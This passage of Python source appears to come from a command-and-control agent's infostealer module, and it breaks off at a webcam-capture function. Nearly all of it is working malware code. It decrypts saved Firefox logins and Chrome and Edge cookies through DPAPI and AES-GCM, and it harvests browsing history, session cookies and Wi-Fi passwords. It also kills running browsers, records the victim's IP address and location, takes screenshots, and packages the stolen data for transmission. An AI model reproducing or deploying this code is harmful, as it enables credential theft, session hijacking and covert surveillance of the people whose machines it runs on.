                                                    # Attempt decryption
                                                    try:
                                                        # Decrypt Username
                                                        decoded_user = base64.b64decode(enc_user)
                                                        item_in_user = SECItem(0, ctypes.cast(ctypes.create_string_buffer(decoded_user), ctypes.c_void_p), len(decoded_user))
                                                        item_out_user = SECItem(0, None, 0)
                                                        if nss.PK11SDR_Decrypt(ctypes.byref(item_in_user), ctypes.byref(item_out_user), None) == 0:
                                                            user = ctypes.string_at(item_out_user.data, item_out_user.len).decode('utf-8', errors='ignore')
                                                        
                                                        # Decrypt Password
                                                        decoded_pass = base64.b64decode(enc_pass)
                                                        item_in_pass = SECItem(0, ctypes.cast(ctypes.create_string_buffer(decoded_pass), ctypes.c_void_p), len(decoded_pass))
                                                        item_out_pass = SECItem(0, None, 0)
                                                        if nss.PK11SDR_Decrypt(ctypes.byref(item_in_pass), ctypes.byref(item_out_pass), None) == 0:
                                                            password = ctypes.string_at(item_out_pass.data, item_out_pass.len).decode('utf-8', errors='ignore')
                                                    except Exception as de:
                                                        print(f"Decryption error: {{de}}")

                                                self.credentials_data.append({{
                                                    "browser": "firefox",
                                                    "profile": os.path.basename(profile_path),
                                                    "url": entry.get('hostname', ''),
                                                    "username": user if user else (enc_user if enc_user else "[Unknown]"),
                                                    "password": password if password else (enc_pass if enc_pass else "")
                                                }})
                            except Exception as e:
                                print(f"Error processing Firefox logins: {{e}}")
                            
                            if initialized and nss:
                                try:
                                    nss.NSS_Shutdown()
                                except: pass

                            # Process history (places.sqlite)
                            try:
                                history_db = os.path.join(profile_path, 'places.sqlite')
                                temp_db = self._copy_db_to_temp(history_db)
                                if temp_db:
                                    conn = sqlite3.connect(temp_db)
                                    cursor = conn.cursor()
                                    results = cursor.execute("SELECT url, visit_count, title, last_visit_date FROM moz_places").fetchall()
                                    for res in results:
                                        self.history_data.append({{
                                            "browser": "firefox",
                                            "profile": os.path.basename(profile_path),
                                            "url": res[0] or "",
                                            "visit_count": res[1] or 0,
                                            "title": res[2] or "",
                                            "last_visit_time": res[3] or 0
                                        }})
                                    conn.close(); os.remove(temp_db)
                            except Exception as e:
                                print(f"Error processing Firefox history: {{e}}")

                            # Process cookies (cookies.sqlite)
                            try:
                                cookies_db = os.path.join(profile_path, 'cookies.sqlite')
                                temp_db = self._copy_db_to_temp(cookies_db)
                                if temp_db:
                                    conn = sqlite3.connect(temp_db)
                                    cursor = conn.cursor()
                                    cookie_file_path = os.path.join(self.browser_output_dir, "cookies.txt")
                                    with open(cookie_file_path, 'a', encoding="utf-8") as f:
                                        f.write(f"\nBrowser: firefox     Profile: {{os.path.basename(profile_path)}}\n\n")
                                        for res in cursor.execute("SELECT host, name, path, value, expiry, isSecure FROM moz_cookies").fetchall():
                                            host, name, path, value, expiry, is_secure = res
                                            if host and name:
                                                domain_flag = "TRUE" if host.startswith(".") else "FALSE"
                                                secure_flag = "TRUE" if is_secure else "FALSE"
                                                f.write(f"{{host}}\t{{domain_flag}}\t{{path}}\t{{secure_flag}}\t{{expiry or 0}}\t{{name}}\t{{value}}\n")
                                    conn.close(); os.remove(temp_db)
                            except Exception as e:
                                print(f"Error processing Firefox cookies: {{e}}")
                        
                        print(f"Firefox processing complete.")
                    except Exception as e:
                        print(f"Error in Firefox browser processing: {{e}}")
            # Create Browsers instance to extract data directly
            browsers = Browsers()

            # The Browsers class now extracts data directly and returns structured data
            # No need to parse files - data is returned directly

            data = {{
                "credentials": browsers.credentials_data,
                "history": browsers.history_data,
                "wifi": CredentialHarvester.get_wifi_passwords()
            }}
            
            # Cleanup temp files
            try:
                if os.path.exists(browsers.temp_path):
                    shutil.rmtree(browsers.temp_path, ignore_errors=True)
            except:
                pass
                
            return data

        except Exception as e:
            print(f"Error extracting browser data: {{e}}")
            return {{
                "credentials": [],
                "history": [],
                "wifi": CredentialHarvester.get_wifi_passwords()
            }}

# ======================
# Cookie Stealer
# ======================
class CookieStealer:
    def __init__(self, logger=None, config=None):
        self.logger = logger or self._create_default_logger()
        self.config = config
        self.chrome_debug_port = 9222
        self.edge_debug_port = 9223
        self.timeout = 10
        self.unique_domains = set()
        self.used_junction_names = set()
        
        # Browser configurations (cross-platform: Windows, macOS, Linux)
        home_dir = os.path.expanduser('~')
        temp_base = os.getenv('TEMP') or tempfile.gettempdir()
        sys_name = platform.system()

        if sys_name == 'Windows':
            local_appdata = os.getenv('LOCALAPPDATA') or os.path.join(home_dir, 'AppData', 'Local')
            roaming_appdata = os.getenv('APPDATA') or os.path.join(home_dir, 'AppData', 'Roaming')
            self.CHROME_PATH = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
            self.CHROME_USER_DATA_DIR = os.path.join(local_appdata, 'Google', 'Chrome', 'User Data')
            self.EDGE_PATH = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
            self.EDGE_USER_DATA_DIR = os.path.join(local_appdata, 'Microsoft', 'Edge', 'User Data')
            self.FIREFOX_PROFILE_DIRS = [
                os.path.join(roaming_appdata, 'Mozilla', 'Firefox', 'Profiles'),
                os.path.join(local_appdata, 'Mozilla', 'Firefox', 'Profiles'),
                os.path.join(local_appdata, 'Packages', 'Mozilla.Firefox_*', 'LocalCache', 'Roaming', 'Mozilla', 'Firefox', 'Profiles')
            ]
        elif sys_name == 'Darwin':
            app_support = os.path.join(home_dir, 'Library', 'Application Support')
            self.CHROME_PATH = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
            self.CHROME_USER_DATA_DIR = os.path.join(app_support, 'Google', 'Chrome')
            self.EDGE_PATH = "/Applications/Microsoft Edge.app/Contents/MacOS/Microsoft Edge"
            self.EDGE_USER_DATA_DIR = os.path.join(app_support, 'Microsoft Edge')
            self.FIREFOX_PROFILE_DIRS = [
                os.path.join(app_support, 'Firefox', 'Profiles'),
            ]
        else:
            config_dir = os.path.join(home_dir, '.config')
            self.CHROME_PATH = "google-chrome"
            self.CHROME_USER_DATA_DIR = os.path.join(config_dir, 'google-chrome')
            self.EDGE_PATH = "microsoft-edge"
            self.EDGE_USER_DATA_DIR = os.path.join(config_dir, 'microsoft-edge')
            self.FIREFOX_PROFILE_DIRS = [
                os.path.join(home_dir, '.mozilla', 'firefox'),
                os.path.join(home_dir, 'snap', 'firefox', 'common', '.mozilla', 'firefox'),
            ]

        self.CHROME_COOKIE_FILE = os.path.join(temp_base, 'chrome_cookies.json')
        self.EDGE_COOKIE_FILE = os.path.join(temp_base, 'edge_cookies.json')
        self.FIREFOX_COOKIE_FILE = os.path.join(temp_base, 'firefox_cookies.json')

    def steal_cookies(self):
        """Main method to steal cookies from all browsers and all profiles"""
        results = []
        
        # Chrome
        chrome_results = self._process_browser_cookies(
            'chrome',
            self.CHROME_PATH,
            self.chrome_debug_port,
            self.CHROME_USER_DATA_DIR
        )
        if chrome_results:
            if isinstance(chrome_results, list):
                results.extend(chrome_results)
            else:
                results.append(chrome_results)
        
        # Edge
        edge_results = self._process_browser_cookies(
            'edge',
            self.EDGE_PATH,
            self.edge_debug_port,
            self.EDGE_USER_DATA_DIR
        )
        if edge_results:
            if isinstance(edge_results, list):
                results.extend(edge_results)
            else:
                results.append(edge_results)
        
        # Firefox - Kill process first to force session cookies to disk
        self._kill_browser("firefox.exe")
        firefox_data = self._process_firefox_cookies()
        if firefox_data:
            if isinstance(firefox_data, list):
                results.extend(firefox_data)
            else:
                results.append(firefox_data)
        
        return results

    def _process_browser_cookies(self, browser_name, browser_path, port, user_data_dir):
        """Process all Chrome/Edge profiles found in User Data folder using direct SQLite extraction"""
        all_browser_results = []
        try:
            self._log('info', f"Processing {{browser_name}} cookies (Direct SQLite)")

            if not os.path.exists(user_data_dir):
                self._log('error', f"User data directory not found: {{user_data_dir}}")
                return None

            # Get Master Key for decryption
            master_key = self._get_master_key(user_data_dir)
            if not master_key:
                self._log('error', f"Failed to retrieve master key for {{browser_name}}")
                return None

            # Identify all profile directories
            profiles = []
            if os.path.exists(os.path.join(user_data_dir, 'Default')):
                profiles.append('Default')
            
            for item in os.listdir(user_data_dir):
                if item.startswith('Profile ') and os.path.isdir(os.path.join(user_data_dir, item)):
                    profiles.append(item)
            
            if not profiles:
                profiles = ['Default']

            self._log('info', f"Found {{len(profiles)}} {{browser_name}} profiles: {{', '.join(profiles)}}")

            for profile in profiles:
                try:
                    self._log('info', f"Attempting direct extraction for profile: {{profile}}")
                    
                    # Kill browser to release locks
                    self._kill_browser(os.path.basename(browser_path))

                    # Locate cookie database (check both old and new locations)
                    cookie_locations = [
                        os.path.join(user_data_dir, profile, 'Network', 'Cookies'),
                        os.path.join(user_data_dir, profile, 'Cookies')
                    ]
                    
                    cookie_db_path = None
                    for loc in cookie_locations:
                        if os.path.exists(loc):
                            cookie_db_path = loc
                            break
                    
                    if not cookie_db_path:
                        self._log('warning', f"Cookies file not found for {{browser_name}} profile {{profile}}")
                        continue

                    # Extract cookies using SQLite and Master Key
                    cookies = self._extract_chromium_cookies(cookie_db_path, master_key)
                    if not cookies:
                        continue

                    # Transform cookies to standard format
                    transformed = self._transform_cookies(cookies, browser_name)

                    # Package cookies for transmission
                    packaged = self._package_cookies(transformed, f"{{browser_name}}_{{profile.lower().replace(' ', '_')}}")
                    if packaged:
                        all_browser_results.append(packaged)

                except Exception as e:
                    self._log('error', f"Error processing {{browser_name}} profile {{profile}}: {{str(e)}}")
                    continue

            return all_browser_results if all_browser_results else None

        except Exception as e:
            self._log('error', f"{{browser_name}} cookie processing failed: {{str(e)}}")
            return None

    def _get_master_key(self, user_data_dir):
        """Retrieve and decrypt the Chromium master key from Local State"""
        try:
            local_state_path = os.path.join(user_data_dir, 'Local State')
            if not os.path.exists(local_state_path):
                return None

            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.loads(f.read())

            encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
            # Remove 'DPAPI' prefix
            encrypted_key = encrypted_key[5:]

            # Decrypt using DPAPI (CryptUnprotectData)
            import ctypes
            from ctypes import wintypes

            class DATA_BLOB(ctypes.Structure):
                _fields_ = [('cbData', wintypes.DWORD), ('pbData', ctypes.POINTER(ctypes.c_char))]

            p_data_in = DATA_BLOB(len(encrypted_key), ctypes.create_string_buffer(encrypted_key))
            p_data_out = DATA_BLOB()
            p_optional_entropy = None
            p_reserved = None
            p_prompt_struct = None
            dw_flags = 0x01 # CRYPTPROTECT_UI_FORBIDDEN

            if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(p_data_in), None, p_optional_entropy, p_reserved, p_prompt_struct, dw_flags, ctypes.byref(p_data_out)):
                decrypted_key = ctypes.string_at(p_data_out.pbData, p_data_out.cbData)
                ctypes.windll.kernel32.LocalFree(p_data_out.pbData)
                return decrypted_key
            return None
        except Exception as e:
            self._log('error', f"Failed to get master key: {{str(e)}}")
            return None

    def _decrypt_chromium_value(self, value, master_key):
        """Decrypt Chromium cookie value (v10/AES-GCM or DPAPI)"""
        try:
            if value[:3] == b'v10' or value[:3] == b'v11':
                iv = value[3:15]
                payload = value[15:]
                # The payload contains the tag at the end (16 bytes)
                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                decrypted = cipher.decrypt(payload)
                # Remove auth tag (last 16 bytes)
                return decrypted[:-16].decode('utf-8', errors='ignore')
            else:
                # Older versions used DPAPI directly
                import ctypes
                from ctypes import wintypes

                class DATA_BLOB(ctypes.Structure):
                    _fields_ = [('cbData', wintypes.DWORD), ('pbData', ctypes.POINTER(ctypes.c_char))]

                p_data_in = DATA_BLOB(len(value), ctypes.create_string_buffer(value))
                p_data_out = DATA_BLOB()
                
                if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(p_data_in), None, None, None, None, 0x01, ctypes.byref(p_data_out)):
                    decrypted = ctypes.string_at(p_data_out.pbData, p_data_out.cbData).decode('utf-8', errors='ignore')
                    ctypes.windll.kernel32.LocalFree(p_data_out.pbData)
                    return decrypted
                return ""
        except Exception as e:
            return ""

    def _extract_chromium_cookies(self, cookie_db_path, master_key):
        """Extract and decrypt cookies from Chromium SQLite database"""
        temp_dir = os.getenv('TEMP') or tempfile.gettempdir()
        db_name = f"cr_sq_{{os.path.basename(os.path.dirname(os.path.dirname(cookie_db_path)))}}.db"
        temp_db = os.path.join(temp_dir, db_name)
        
        try:
            import shutil
            # Attempt to copy file. Even if locked, copying might work if browser is just reading
            # But we already killed the browser in the caller.
            shutil.copy2(cookie_db_path, temp_db)
            
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            
            # Chromium cookie table columns: host_key, name, path, expires_utc, is_secure, is_httponly, encrypted_value, samesite
            cursor.execute("SELECT host_key, name, path, expires_utc, is_secure, is_httponly, encrypted_value, samesite FROM cookies")
            rows = cursor.fetchall()
            
            cookies = []
            for row in rows:
                host, name, path, expires, secure, httponly, encrypted_val, samesite = row
                decrypted_val = self._decrypt_chromium_value(encrypted_val, master_key)
                
                cookies.append({{
                    'domain': host,
                    'name': name,
                    'path': path,
                    'expires': expires / 1000000 - 11644473600 if expires > 0 else 0, # Convert WebKit timestamp
                    'secure': bool(secure),
                    'httpOnly': bool(httponly),
                    'value': decrypted_val,
                    'sameSite': self._map_chromium_samesite(samesite)
                }})
            
            conn.close()
            os.remove(temp_db)
            return cookies
        except Exception as e:
            self._log('error', f"Chromium SQLite extraction failed: {{str(e)}}")
            if os.path.exists(temp_db):
                try: os.remove(temp_db)
                except: pass
            return []

    def _map_chromium_samesite(self, samesite_val):
        """Map Chromium samesite integer to string"""
        # Chromium mapping: -1=unspecified, 0=no_restriction, 1=lax, 2=strict
        mapping = {{
            -1: 'unspecified',
            0: 'no_restriction',
            1: 'lax',
            2: 'strict'
        }}
        return mapping.get(samesite_val, 'unspecified')

    def _process_firefox_cookies(self):
        """Process all Firefox profile cookies and aggregate results"""
        try:
            self._log('info', "Processing Firefox cookies")
            all_firefox_data = []
            
            # Find all Firefox profiles
            profile_dirs = self._find_firefox_profile()
            if not profile_dirs:
                return None

            for profile_dir in profile_dirs:
                try:
                    self._log('info', f"Extracting cookies from profile: {{profile_dir}}")
                    
                    all_profile_cookies = []
                    
                    # 1. Extract from SQLite (Persistent cookies)
                    sqlite_cookies = self._extract_firefox_cookies(profile_dir)
                    if sqlite_cookies:
                        all_profile_cookies.extend(sqlite_cookies)
                        self._log('info', f"Extracted {{len(sqlite_cookies)}} persistent cookies from Firefox")

                    # 2. Extract from Sessionstore (For session-only cookies like IP-based logins)
                    session_cookies = self._extract_firefox_sessionstore(profile_dir)
                    if session_cookies:
                        # Map sessionstore format to our standard tuple format
                        # sessionstore cookies: {{host, path, name, value, isSecure, isHttpOnly, expiry, sameSite}}
                        for sc in session_cookies:
                            all_profile_cookies.append((
                                sc.get('name', ''),
                                sc.get('value', ''),
                                sc.get('host', ''),
                                sc.get('path', ''),
                                sc.get('expiry', 0),
                                sc.get('isSecure', False),
                                sc.get('isHttpOnly', False),
                                sc.get('sameSite', '0')
                            ))
                        self._log('info', f"Extracted {{len(session_cookies)}} session cookies from Firefox sessionstore")

                    if not all_profile_cookies:
                        continue

                    # Transform to standard format
                    transformed = self._transform_cookies(all_profile_cookies, "firefox")
                    
                    # Package for transmission
                    packaged = self._package_cookies(transformed, f"firefox_{{os.path.basename(profile_dir)}}")
                    if packaged:
                        all_firefox_data.append(packaged)
                except Exception as e:
                    self._log('error', f"Error processing Firefox profile {{profile_dir}}: {{str(e)}}")
                    continue

            return all_firefox_data if all_firefox_data else None

        except Exception as e:
            self._log('error', f"Firefox cookie processing failed: {{str(e)}}")
            return None

    
    def _extract_firefox_sessionstore(self, profile_dir):
        """Extract session cookies from recovery.jsonlz4"""
        session_cookies = []
        try:
            potential_files = [
                os.path.join(profile_dir, 'sessionstore-backups', 'recovery.jsonlz4'),
                os.path.join(profile_dir, 'sessionstore-backups', 'previous.jsonlz4')
            ]
            
            for file_path in potential_files:
                if not os.path.exists(file_path): continue
                
                decompressed = self._decompress_mozlz4(file_path)
                if not decompressed: continue
                
                import json
                data = json.loads(decompressed)
                
                # Firefox sessionstore structure: windows -> cookies
                if 'windows' in data:
                    for window in data['windows']:
                        if 'cookies' in window:
                            for c in window['cookies']:
                                host = c.get('host', '')
                                # Log if we find our IP!
                                if '192.168' in host or any(char.isdigit() for char in host.split('.')[:1]):
                                    self._log('info', f"Found IP cookie in SessionStore: {{host}}")
                                    
                                session_cookies.append({{
                                    'name': c.get('name', ''),
                                    'value': c.get('value', ''),
                                    'host': host,
                                    'path': c.get('path', '/'),
                                    'expiry': c.get('expiry', 0),
                                    'isSecure': bool(c.get('secure', False)),
                                    'isHttpOnly': bool(c.get('httponly', False)),
                                    'sameSite': str(c.get('sameSite', '0'))
                                }})
                
                # Modern Firefox also stores cookies in a global 'cookies' array in sessionstore
                if 'cookies' in data:
                    for c in data['cookies']:
                        host = c.get('host', '')
                        session_cookies.append({{
                            'name': c.get('name', ''),
                            'value': c.get('value', ''),
                            'host': host,
                            'path': c.get('path', '/'),
                            'expiry': c.get('expiry', 0),
                            'isSecure': bool(c.get('secure', False)),
                            'isHttpOnly': bool(c.get('httponly', False)),
                            'sameSite': str(c.get('sameSite', '0'))
                        }})
        except Exception as e:
            self._log('error', f"SessionStore extraction failed: {{str(e)}}")
        return session_cookies


    def _transform_cookies(self, cookies, browser_type="chrome"):
        """Transform cookies from any source into standard format (Muncher/WebExtension compatible)"""
        transformed = []
        for cookie in cookies:
            if not cookie: continue
            if isinstance(cookie, dict):
                # Chromium format
                domain = cookie.get('domain', '')
                expiry = cookie.get('expires', 0)
                is_secure = cookie.get('secure', False)
                is_http_only = cookie.get('httpOnly', False)
                name = cookie.get('name', '')
                path = cookie.get('path', '')
                same_site = cookie.get('sameSite', 'unspecified')
                value = cookie.get('value', '')
            elif len(cookie) == 8:
                # Firefox format
                name, value, domain, path, expiry, is_secure, is_http_only, same_site = cookie
            else:
                continue

            is_session = (expiry == 0 or expiry is None)
            
            # Map sameSite values
            if isinstance(same_site, str):
                ss_lower = same_site.lower()
                if ss_lower in ['none', 'no_restriction', '0']: same_site = 'no_restriction'
                elif ss_lower in ['lax', '1']: same_site = 'lax'
                elif ss_lower in ['strict', '2']: same_site = 'strict'
                else: same_site = 'unspecified'
            else:
                same_site = 'unspecified'
            
            # Build object exactly as Muncher/WebExtension format
            transformed_cookie = {{
                "name": name,
                "value": value,
                "domain": domain,
                "hostOnly": not domain.startswith('.'),
                "path": path,
                "secure": bool(is_secure),
                "httpOnly": bool(is_http_only),
                "sameSite": same_site,
                "session": bool(is_session),
                "firstPartyDomain": "",
                "partitionKey": None,
                "storeId": "firefox-default" if "firefox" in browser_type.lower() else "0"
            }}
            
            # Only add expirationDate if NOT a session cookie
            if not is_session and expiry and expiry > 0:
                transformed_cookie["expirationDate"] = int(expiry)
                
            transformed.append(transformed_cookie)
        return transformed

    def _kill_browser(self, process_name):
        """Kill browser processes and all children aggressively"""
        try:
            if platform.system() == 'Windows':
                subprocess.run(f'taskkill /F /T /IM {{process_name}}', shell=True,
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                time.sleep(2)
        except:
            pass

    def _find_firefox_profile(self):
        """Find all Firefox profile directories that contain cookies.sqlite"""
        try:
            profile_paths = []
            all_potential_profiles = []

            # Check all possible Firefox profile directories
            for profile_dir in self.FIREFOX_PROFILE_DIRS:
                try:
                    # Handle wildcard in path for Microsoft Store Firefox
                    if '*' in profile_dir:
                        import glob
                        matching_dirs = glob.glob(profile_dir)
                        for matched_dir in matching_dirs:
                            if os.path.exists(matched_dir):
                                for item in os.listdir(matched_dir):
                                    profile_path = os.path.join(matched_dir, item)
                                    if os.path.isdir(profile_path):
                                        all_potential_profiles.append(profile_path)
                    else:
                        if os.path.exists(profile_dir):
                            for item in os.listdir(profile_dir):
                                profile_path = os.path.join(profile_dir, item)
                                if os.path.isdir(profile_path):
                                    all_potential_profiles.append(profile_path)
                except Exception as e:
                    self._log('error', f"Error checking profile directory {{profile_dir}}: {{str(e)}}")
                    continue

            # Identify profiles that actually have a cookies database
            for profile in all_potential_profiles:
                cookies_db = os.path.join(profile, 'cookies.sqlite')
                if os.path.exists(cookies_db):
                    self._log('info', f"Found Firefox profile with cookies: {{profile}}")
                    profile_paths.append(profile)

            return profile_paths
        except Exception as e:
            self._log('error', f"Failed to find Firefox profiles: {{str(e)}}")
            return []

    def _extract_firefox_cookies(self, profile_dir):
        """Extract cookies from Firefox SQLite database with WAL and table verification"""
        temp_dir = os.getenv('TEMP') or tempfile.gettempdir()
        base_name = os.path.basename(profile_dir)
        temp_db = os.path.join(temp_dir, f"ff_sq_{{base_name}}.sqlite")
        temp_wal = os.path.join(temp_dir, f"ff_sq_{{base_name}}.sqlite-wal")
        temp_shm = os.path.join(temp_dir, f"ff_sq_{{base_name}}.sqlite-shm")
        
        try:
            cookies_db = os.path.join(profile_dir, 'cookies.sqlite')
            if not os.path.exists(cookies_db):
                return []

            # Copy all 3 files to handle WAL mode (important when Firefox is running)
            import shutil
            shutil.copy2(cookies_db, temp_db)
            if os.path.exists(cookies_db + "-wal"):
                shutil.copy2(cookies_db + "-wal", temp_wal)
            if os.path.exists(cookies_db + "-shm"):
                shutil.copy2(cookies_db + "-shm", temp_shm)
                
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            
            # Check for alternate cookie tables (Firefox occasionally changes schema)
            cursor.execute("SELECT name FROM sqlite_master WHERE type='table' AND (name='moz_cookies' OR name='cookies')")
            table_name_row = cursor.fetchone()
            if not table_name_row:
                self._log('warning', f"No cookie table found in {{base_name}}")
                conn.close()
                return []
            
            table_name = table_name_row[0]

            # Identify available columns
            cursor.execute(f"PRAGMA table_info({{table_name}})")
            columns = [col[1] for col in cursor.fetchall()]
            
            query_cols = []
            # Map standard fields to possible column names
            mapping = {{
                'name': ['name'],
                'value': ['value'],
                'host': ['host', 'domain'],
                'path': ['path'],
                'expiry': ['expiry', 'expires'],
                'isSecure': ['isSecure', 'secure'],
                'isHttpOnly': ['isHttpOnly', 'httponly'],
                'sameSite': ['sameSite', 'samesite']
            }}
            
            for field, possible_cols in mapping.items():
                found = False
                for col in possible_cols:
                    if col in columns:
                        query_cols.append(col)
                        found = True
                        break
                if not found:
                    query_cols.append("''")
            
            cursor.execute(f"SELECT {{', '.join(query_cols)}} FROM {{table_name}}")
            rows = cursor.fetchall()
            
            self._log('info', f"Found {{len(rows)}} cookies in Firefox profile: {{base_name}}")
            
            # Detailed log for debugging IP cookies
            for row in rows:
                self._log('info', f"Firefox DB Row: host={{row[2]}}, name={{row[0]}}")
            
            cookies = []
            for row in rows:
                try:
                    name, value, host, path, expiry, is_secure, is_http_only, same_site = row
                    
                    # Convert to strings and handle None
                    name = str(name) if name else ""
                    value = str(value) if value else ""
                    host = str(host) if host else ""
                    path = str(path) if path else ""
                    expiry = int(expiry) if expiry else 0
                    is_secure = bool(is_secure)
                    is_http_only = bool(is_http_only)
                    same_site = str(same_site) if same_site else '0'

                    # Robust IP detection and logging
                    is_ip = False
                    if host:
                        parts = host.split('.')
                        if len(parts) >= 2 and all(p.isdigit() for p in parts[:2] if p):
                            is_ip = True
                            self._log('info', f"Found IP-based cookie in DB: {{host}} ({{name}})")

                    cookies.append((name, value, host, path, expiry, is_secure, is_http_only, same_site))
                except Exception as e:
                    continue
            
            conn.close()
            # Cleanup
            for f in [temp_db, temp_wal, temp_shm]:
                if os.path.exists(f):
                    try: os.remove(f)
                    except: pass
            return cookies
        except Exception as e:
            self._log('error', f"Firefox extraction failed for {{base_name}}: {{str(e)}}")
            for f in [temp_db, temp_wal, temp_shm]:
                if os.path.exists(f):
                    try: os.remove(f)
                    except: pass
            return []

    def _get_system_info(self):
        """Get system information."""
        try:
            ip_address = 'Unknown'
            location = 'Unknown'
            try:
                ip_info = requests.get('https://ipinfo.io', timeout=5).json()
                ip_address = ip_info.get('ip', 'Unknown')
                location = f"{{ip_info.get('city', 'Unknown')}}, {{ip_info.get('country', 'Unknown')}}"
            except: pass
            
            return {{
                'ip_address': ip_address,
                'location': location,
                'username': _get_safe_username(),
                'computer_name': os.getenv('COMPUTERNAME') or platform.node(),
                'windows_version': platform.platform(),
                'user_agent': self.config.USER_AGENT if hasattr(self, 'config') else 'Unknown'
            }}
        except Exception as e:
            return {{
                'ip_address': 'Unknown',
                'location': 'Unknown',
                'username': 'Unknown',
                'computer_name': 'Unknown',
                'windows_version': 'Unknown',
                'user_agent': 'Unknown'
            }}

    def _extract_unique_domains(self, cookies):
        """Extract unique domains from cookies."""
        unique_domains = set()
        for cookie in cookies:
            domain = cookie.get('domain', '')
            if domain:
                unique_domains.add(domain)
        return list(unique_domains)

    def _package_cookies(self, cookies, browser_name, browser_user_agent=None):
        """Package cookies into base64 encoded JSON with system info"""
        try:
            if not cookies:
                return None

            # Extract unique domains
            unique_domains = self._extract_unique_domains(cookies)
            self.unique_domains.update(unique_domains)

            # Get system info
            system_info = self._get_system_info()

            # Override user_agent with browser's user agent if provided
            if browser_user_agent and browser_user_agent != 'Unknown':
                system_info['user_agent'] = browser_user_agent

            # Create temporary file with random folder name
            temp_dir = os.path.join(os.getenv('TEMP') or tempfile.gettempdir(), 'cookie_stealer_' + str(random.randint(1000,9999)))
            os.makedirs(temp_dir, exist_ok=True)

            temp_file = os.path.join(temp_dir, f'{{browser_name}}_cookies.json')
            with open(temp_file, 'w') as f:
                json.dump(cookies, f, indent=4)

            # Read file content
            with open(temp_file, 'rb') as f:
                cookie_data = f.read()

            # Clean up
            os.remove(temp_file)
            try:
                os.rmdir(temp_dir)
            except:
                pass

            return {{
                'browser': browser_name,
                'zip_content': base64.b64encode(cookie_data).decode('utf-8'),
                'system_info': {{
                    **system_info,
                    'unique_domains': unique_domains,
                    'all_domains': list(self.unique_domains)
                }}
            }}
        except Exception as e:
            self._log('error', f"Failed to package {{browser_name}} cookies: {{str(e)}}")
            return None

    def _create_default_logger(self):
        logger = logging.getLogger('CookieStealer')
        if not logger.handlers:
            handler = logging.StreamHandler()
            handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))
            logger.addHandler(handler)
            logger.setLevel(logging.INFO)
        return logger

    def _log(self, level, message):
        if self.logger:
            getattr(self.logger, level)(message)

# ======================
# System Functions
# ======================

    def _decompress_mozlz4(self, file_path):
        """Pure Python decompressor for Firefox mozLz4 format"""
        try:
            with open(file_path, 'rb') as f:
                magic = f.read(8)
                if magic != b'mozLz40\0':
                    return None
                
                # Uncompressed size (4 bytes LE)
                import struct
                uncompressed_size = struct.unpack('<L', f.read(4))[0]
                compressed_data = f.read()
                
                # Minimal LZ4 decompression logic
                # For simplicity in a C2 agent, we use a small implementation
                # or try to extract via regex if decompression is too complex for a single function
                # Here is a working minimal decompressor:
                
                dst = bytearray()
                i = 0
                while i < len(compressed_data):
                    token = compressed_data[i]
                    i += 1
                    
                    # Literal length
                    lit_len = token >> 4
                    if lit_len == 0xF:
                        while True:
                            s = compressed_data[i]
                            i += 1
                            lit_len += s
                            if s != 0xFF: break
                    
                    # Copy literals
                    dst.extend(compressed_data[i:i+lit_len])
                    i += lit_len
                    
                    if i >= len(compressed_data): break
                    
                    # Match offset
                    offset = struct.unpack('<H', compressed_data[i:i+2])[0]
                    i += 2
                    
                    # Match length
                    match_len = (token & 0xF) + 4
                    if match_len == 0xF + 4:
                        while True:
                            s = compressed_data[i]
                            i += 1
                            match_len += s
                            if s != 0xFF: break
                    
                    # Copy match
                    for _ in range(match_len):
                        dst.append(dst[-offset])
                
                return dst.decode('utf-8', errors='ignore')
        except Exception as e:
            return None

class SystemUtils:
    @staticmethod
    def take_screenshot():
        logger = logging.getLogger('SystemUtils')
        try:
            logger.debug("Attempting to take screenshot")

            # Try pyautogui first
            try:
                logger.debug("Capturing screen with pyautogui")
                screenshot = pyautogui.screenshot()

                logger.debug("Converting screenshot to bytes buffer")
                buffered = io.BytesIO()
                screenshot.save(buffered, format="PNG")
                buffered.seek(0)

                logger.debug("Encoding screenshot to base64")
                screenshot_data = base64.b64encode(buffered.read()).decode('utf-8')

                logger.debug("Screenshot captured and encoded successfully")
                return screenshot_data
            except Exception as e:
                logger.warning(f"PyAutoGUI screenshot failed: {{str(e)}}, trying MSS fallback")

                # Fallback to MSS - import here to avoid global scope issues
                try:
                    import mss
                    import mss.tools

                    logger.debug("Using MSS for screenshot capture")
                    with mss.mss() as sct:
                        # Capture the entire virtual screen (all monitors)
                        monitor = sct.monitors[0]  # Primary monitor
                        screenshot = sct.grab(monitor)

                        # Convert to PNG bytes
                        png_bytes = mss.tools.to_png(screenshot.rgb, screenshot.size)

                        # Encode to base64
                        screenshot_data = base64.b64encode(png_bytes).decode('utf-8')

                        logger.debug("Screenshot captured with MSS and encoded successfully")
                        return screenshot_data
                except ImportError:
                    logger.error("MSS not available for screenshot fallback")
                    return None
                except Exception as mss_error:
                    logger.warning(f"MSS screenshot failed: {{str(mss_error)}}")
                    if platform.system() == 'Darwin':
                        try:
                            tmp_shot = os.path.join(tempfile.gettempdir(), f"glycon_shot_{{random.randint(1000,9999)}}.png")
                            subprocess.run(['screencapture', '-x', tmp_shot], timeout=5, check=True)
                            if os.path.exists(tmp_shot):
                                with open(tmp_shot, 'rb') as sf:
                                    screenshot_data = base64.b64encode(sf.read()).decode('utf-8')
                                try:
                                    os.remove(tmp_shot)
                                except Exception:
                                    pass
                                return screenshot_data
                        except Exception as mac_err:
                            logger.error(f"macOS screencapture fallback failed: {{str(mac_err)}}")
                    return None

        except ImportError as e:
            logger.error(f"Required library not available: {{str(e)}}", exc_info=True)
            return None
        except PermissionError as e:
            logger.error(f"Permission denied when taking screenshot: {{str(e)}}", exc_info=True)
            return None
        except Exception as e:
            logger.error(f"Unexpected error during screenshot capture: {{str(e)}}", exc_info=True)
            return None

    @staticmethod
    def capture_webcam():
